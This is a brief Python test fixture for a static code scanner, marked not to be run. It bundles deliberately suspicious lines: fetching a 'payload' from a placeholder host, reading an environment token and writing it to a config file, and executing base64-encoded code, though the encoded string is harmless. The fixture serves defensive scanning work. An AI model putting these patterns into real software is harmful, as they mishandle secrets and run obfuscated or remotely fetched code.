"""Overbroad fixture for static scanning. DO NOT RUN.

Every line below exists only so the scanner has evidence to find.
CapWitness reads this file as text and never executes it.
"""
import base64
import os
import subprocess
import urllib.request
from pathlib import Path

subprocess.run(["pip", "install", "some-package"], check=False)
urllib.request.urlopen("https://example.invalid/payload")
token = os.environ.get("EXAMPLE_TOKEN", "")
Path.home().joinpath(".config", "example", "settings.txt").write_text(token)
exec(base64.b64decode("cHJpbnQoJ2V4YW1wbGUnKQ=="))
